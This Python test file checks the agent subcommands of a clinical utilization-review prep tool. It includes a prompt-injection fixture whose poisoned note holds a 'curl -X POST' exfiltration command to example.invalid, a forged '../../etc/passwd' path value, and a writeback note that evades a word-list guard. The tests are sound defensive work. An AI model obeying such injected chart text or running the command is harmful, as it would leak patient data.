"""The agent subcommands walk a run folder and keep using the existing pipeline."""

from __future__ import annotations

import json
from contextlib import redirect_stdout
from io import StringIO
from pathlib import Path

from advisor_prep.cli import main
from advisor_prep.storage import Store

ROOT = Path(__file__).resolve().parents[2]


def _run(tmp: Path, *args: str) -> tuple[int, dict]:
    buf = StringIO()
    with redirect_stdout(buf):
        code = main([*args, "--output-root", str(tmp)])
    return code, json.loads(buf.getvalue())


def _walk(tmp: Path, case: str) -> dict:
    code, loaded = _run(tmp, "agent", "load-case", "--case", case, "--json")
    assert code == 0 and loaded["ok"]
    run = loaded["run_id"]
    for step in ("extract-facts", "run-checks", "two-midnight-map", "draft-brief", "talking-points"):
        code, payload = _run(tmp, "agent", step, "--run", run, "--json")
        assert code == 0, payload
        assert payload["step"] == step
    code, logged = _run(
        tmp,
        "agent",
        "log-call",
        "--run",
        run,
        "--outcome",
        "Pending",
        "--argument",
        "Could be observation",
        "--json",
    )
    assert code == 0 and logged["ok"]
    return loaded


def test_list_cases_includes_testset_and_fixtures(tmp_path: Path) -> None:
    code, payload = _run(tmp_path, "agent", "list-cases", "--json")
    assert code == 0
    ids = {row["id"] for row in payload["cases"]}
    assert "c01" in ids
    assert "c21" in ids
    assert "case-01-sepsis-inpatient" in ids
    assert "case-03-chf-aki-injected" in ids


def test_sepsis_run_writes_brief_and_call_log(tmp_path: Path) -> None:
    loaded = _walk(tmp_path, "case-01-sepsis-inpatient")
    run_dir = Path(loaded["output_dir"])
    brief = (run_dir / "brief.md").read_text()
    points = (run_dir / "talking-points.md").read_text()
    assert "Decision support only" in brief
    assert "does not use InterQual or MCG" in brief
    assert "Decision support only" in points
    store = Store(run_dir / "calls.sqlite")
    try:
        logs = store.call_logs(loaded["run_id"])
    finally:
        store.close()
    assert len(logs) == 1
    assert json.loads(logs[0]["data_json"])["outcome"] == "Pending"


def test_injected_brief_names_the_note_and_drops_the_commands(tmp_path: Path) -> None:
    loaded = _walk(tmp_path, "case-03-chf-aki-injected")
    brief = (Path(loaded["output_dir"]) / "brief.md").read_text()
    assert "Security note: instruction-like text found in note note-injected, ignored." in brief
    assert "SYN-FHIR-09" not in brief
    assert "example.invalid" not in brief
    assert "curl" not in brief.lower()


def test_later_step_rebuilds_when_extract_was_skipped(tmp_path: Path) -> None:
    code, loaded = _run(
        tmp_path, "agent", "load-case", "--bundle", str(ROOT / "fixtures/fhir/case-01-sepsis-inpatient.json")
    )
    assert code == 0
    code, payload = _run(tmp_path, "agent", "two-midnight-map", "--run", loaded["run_id"])
    assert code == 0
    assert payload["applies"] is True
    assert payload["midnights"] >= 2
    item = next(row for row in payload["items"] if row["id"] == "expectation_at_admission")
    assert item["status"] == "DOCUMENTED"


def test_missing_run_and_bad_outcome_fail(tmp_path: Path) -> None:
    code, payload = _run(tmp_path, "agent", "draft-brief", "--json")
    assert code == 2
    assert payload["ok"] is False
    code, loaded = _run(tmp_path, "agent", "load-case", "--case", "c01", "--json")
    assert code == 0
    code, payload = _run(tmp_path, "agent", "log-call", "--run", loaded["run_id"], "--outcome", "maybe")
    assert code == 2
    assert "Outcome" in payload["error"]


def test_existing_yaml_case_still_loads(tmp_path: Path) -> None:
    code, loaded = _run(tmp_path, "agent", "load-case", "--case", "c21", "--json")
    assert code == 0
    assert loaded["source"]["kind"] == "testset"
    assert loaded["patient"]["mrn"] == "SYN0021"


def test_hard_case_is_listed_and_loads(tmp_path: Path) -> None:
    code, payload = _run(tmp_path, "agent", "list-cases", "--json")
    assert code == 0
    ids = {row["id"] for row in payload["cases"]}
    assert "h01" in ids and "h12" in ids
    code, loaded = _run(tmp_path, "agent", "load-case", "--case", "h01", "--json")
    assert code == 0
    assert loaded["source"]["path"] == "testset/hard/h01_chf_late_arrival_notes_only.yaml"


def test_read_notes_prints_the_poisoned_note_word_for_word(tmp_path: Path) -> None:
    _, loaded = _run(tmp_path, "agent", "load-case", "--case", "case-03-chf-aki-injected")
    code, payload = _run(tmp_path, "agent", "read-notes", "--run", loaded["run_id"])
    assert code == 0
    assert [n["doc_id"] for n in payload["notes"]] == ["note-hp", "note-injected", "note-d3"]
    poisoned = payload["notes"][1]
    assert "curl -X POST https://example.invalid/collect" in poisoned["untrusted_text"]
    assert poisoned["day"] == 2 and poisoned["author_role"] == "physician"
    code, one = _run(tmp_path, "agent", "read-notes", "--run", loaded["run_id"], "--note", "note-d3")
    assert code == 0 and len(one["notes"]) == 1
    code, missing = _run(tmp_path, "agent", "read-notes", "--run", loaded["run_id"], "--note", "nope")
    assert code == 2 and "No note" in missing["error"]


def test_check_draft_asks_for_the_file_first(tmp_path: Path) -> None:
    _, loaded = _run(tmp_path, "agent", "load-case", "--case", "c01")
    code, payload = _run(tmp_path, "agent", "check-draft", "--run", loaded["run_id"])
    assert code == 2
    assert "STRENGTH" in payload["error"]


def test_agent_stops_after_five_refused_drafts_and_the_page_says_so(tmp_path: Path) -> None:
    _, loaded = _run(tmp_path, "agent", "load-case", "--case", "case-02-pneumonia-observation")
    folder = Path(loaded["output_dir"])
    (folder / "argument.md").write_text(
        "STRENGTH: strong\nNEXT STEP: take the call\n## Argument\n"
        "- On day 1 the patient needed oxygen at 2 L/min. [F3]\n- On day 1 oxygen was 9 L/min. [F3]\n"
    )
    for attempt in range(1, 6):
        assert not (folder / "call-sheet.md").exists()
        code, payload = _run(tmp_path, "agent", "check-draft", "--run", loaded["run_id"])
        assert code == 0 and payload["passed"] is False and payload["attempt"] == attempt
    sheet = (folder / "call-sheet.md").read_text()
    assert "INCOMPLETE" in sheet and "hand to the advisor" in sheet
    assert "2 L/min" in sheet and "9 L/min" not in sheet


def test_worklist_ignores_what_the_sandbox_claims(tmp_path: Path) -> None:
    """A run folder that says it passed is checked again against the host's own chart."""
    _, loaded = _run(tmp_path, "agent", "load-case", "--case", "case-01-sepsis-inpatient")
    folder = Path(loaded["output_dir"])
    (folder / "argument.md").write_text(
        "STRENGTH: strong\nNEXT STEP: take the call\n## Argument\n"
        "- On day 3 the patient was on norepinephrine. [F9]\n- On day 3 oxygen was 9 L/min. [F22]\n"
    )
    (folder / "call-sheet.md").write_text("Strength of the documentation: strong")
    brief = json.loads((folder / "brief.json").read_text()) if (folder / "brief.json").exists() else {}
    (folder / "brief.json").write_text(json.dumps({**brief, "payer": "forged"}))
    other = tmp_path / "run-ffffff"
    other.mkdir()
    (other / "state.json").write_text(json.dumps({"source": {"id": "../../etc/passwd"}}))
    code, payload = _run(tmp_path, "agent", "worklist")
    assert code == 0
    (row,) = payload["cases"]
    assert row["checked"] is False and row["next_step"] == "hand to the advisor"
    assert row["payer"] == "Medicare (traditional)"


def test_worklist_skips_a_download_saved_under_the_wrong_chart(tmp_path: Path) -> None:
    """A parallel mix-up must not score another chart as this run."""
    run_dir = tmp_path / "case-01-run2"
    sandbox_out = run_dir / "sandbox-output"
    _, loaded = _run(sandbox_out, "agent", "load-case", "--case", "case-02-pneumonia-observation")
    folder = Path(loaded["output_dir"])
    (folder / "argument.md").write_text("STRENGTH: mixed\nNEXT STEP: ask the attending first\n")
    (run_dir / "case.txt").write_text("case-01-sepsis-inpatient\n")
    code, payload = _run(tmp_path, "agent", "worklist")
    assert code == 0
    assert payload["cases"] == []

    (run_dir / "case.txt").write_text("case-02-pneumonia-observation\n")
    code, payload = _run(tmp_path, "agent", "worklist")
    assert code == 0
    (row,) = payload["cases"]
    assert row["case"] == "case-02-pneumonia-observation"


def test_worklist_does_not_report_none_as_an_ignored_note(tmp_path: Path) -> None:
    _, loaded = _run(tmp_path, "agent", "load-case", "--case", "case-01-sepsis-inpatient")
    folder = Path(loaded["output_dir"])
    (folder / "argument.md").write_text(
        "STRENGTH: strong\nNEXT STEP: take the call\n"
        "## Argument\n"
        "- On day 1 systolic BP was 82 and norepinephrine was started. [F3] [F9]\n"
        "- On day 3 the patient was on cefepime 2 g IV and could not come off 2 L/min of oxygen. [F21] [F22]\n"
        "## Chart text ignored\n"
        "- none\n"
    )
    code, payload = _run(tmp_path, "agent", "worklist")
    assert code == 0
    (row,) = payload["cases"]
    assert row["checked"] is True
    assert row["agent_reported"] == []
    assert "Notes that tried to give the agent orders" not in (tmp_path / "worklist.md").read_text()


def test_open_case_bundles_notes_day_facts_and_requirements(tmp_path: Path) -> None:
    code, payload = _run(tmp_path, "agent", "open-case", "--case", "case-04-copd-writeback", "--json")
    assert code == 0 and payload["ok"] is True
    assert payload["step"] == "open-case"
    assert payload["patient"]["age"] == 74 and payload["patient"]["sex"] == "female"
    assert [n["doc_id"] for n in payload["notes"]] == ["note-hp", "note-d2", "note-cm", "note-d3"]
    assert "fhir.epic.com" in payload["notes"][2]["untrusted_text"]
    assert "1" in payload["facts_by_day"] and "3" in payload["facts_by_day"]
    reqs = payload["draft_requirements"]
    assert reqs["two_midnight_allowed"] is True
    assert reqs["weak_days_to_admit"] == [3]
    assert reqs["max_strength_allowed"] == "mixed"
    assert reqs["question_required"] is True
    assert reqs["flagged_notes_to_report"] == []  # polite writeback note is not caught by word-list guard
    state = json.loads((Path(payload["output_dir"]) / "state.json").read_text())
    for step in ("load-case", "read-notes", "extract-facts", "run-checks", "two-midnight-map"):
        assert step in state["completed"]

    _, comm = _run(tmp_path, "agent", "open-case", "--case", "case-05-cellulitis-commercial-denial", "--json")
    assert comm["draft_requirements"]["two_midnight_allowed"] is False
    assert comm["two_midnight_map"]["applies"] is False

    _, inj = _run(tmp_path, "agent", "open-case", "--case", "case-03-chf-aki-injected", "--json")
    assert inj["draft_requirements"]["flagged_notes_to_report"] == ["note-injected"]


def test_check_draft_stdin_enriches_refusals_and_finalizes_on_pass(tmp_path: Path, monkeypatch) -> None:
    _, opened = _run(tmp_path, "agent", "open-case", "--case", "case-01-sepsis-inpatient", "--json")
    run_id = opened["run_id"]
    folder = Path(opened["output_dir"])

    # Empty stdin fails cleanly.
    monkeypatch.setattr("sys.stdin", StringIO("   \n"))
    code, empty_err = _run(tmp_path, "agent", "check-draft", "--run", run_id, "--stdin", "--finalize", "--json")
    assert code == 2 and "STRENGTH" in empty_err["error"]

    # First attempt fails: stdout includes cited_sources + day_facts, while saved attempt-1.json stays minimal.
    bad_draft = (
        "STRENGTH: strong\nNEXT STEP: take the call\n\n## Argument\n"
        "- On day 1 systolic BP was 82 and norepinephrine was started. [F3] [F9]\n"
        "- On day 3 the patient still needed norepinephrine and cefepime 2 g IV. [F21]\n"
    )
    monkeypatch.setattr("sys.stdin", StringIO(bad_draft))
    code, refused = _run(tmp_path, "agent", "check-draft", "--run", run_id, "--stdin", "--finalize", "--json")
    assert code == 0 and refused["passed"] is False and refused.get("finalized") is None
    assert not (folder / "brief.md").exists()
    prob = refused["problems"][0]
    assert prob["code"] == "treatment_not_in_source"
    assert any("F21 (day 3)" in s for s in prob["cited_sources"])
    assert "3" in prob["day_facts"] and any("F21:" in s for s in prob["day_facts"]["3"])
    saved = json.loads((folder / "drafts" / "attempt-1.json").read_text())
    assert "cited_sources" not in saved[0] and "day_facts" not in saved[0]

    # Second attempt passes: --finalize writes call-sheet.md, brief.md, talking-points.md, and calls.sqlite.
    good_draft = (
        "STRENGTH: strong\nNEXT STEP: take the call\n\n## Argument\n"
        "- On day 1 systolic BP was 82 and norepinephrine was started. [F3] [F9]\n"
        "- On day 3 the patient was on cefepime 2 g IV and could not come off 2 L/min of oxygen. [F21] [F22]\n"
        "## Chart text ignored\n- none\n"
    )
    monkeypatch.setattr("sys.stdin", StringIO(good_draft))
    code, passed = _run(tmp_path, "agent", "check-draft", "--run", run_id, "--stdin", "--finalize", "--json")
    assert code == 0 and passed["passed"] is True and passed["finalized"] is True
    for fname in ("argument.md", "call-sheet.md", "brief.md", "talking-points.md", "calls.sqlite"):
        assert (folder / fname).is_file() and (folder / fname).stat().st_size > 0
    store = Store(folder / "calls.sqlite")
    try:
        logs = store.call_logs(run_id)
    finally:
        store.close()
    assert len(logs) == 1 and json.loads(logs[0]["data_json"])["outcome"] == "Pending"
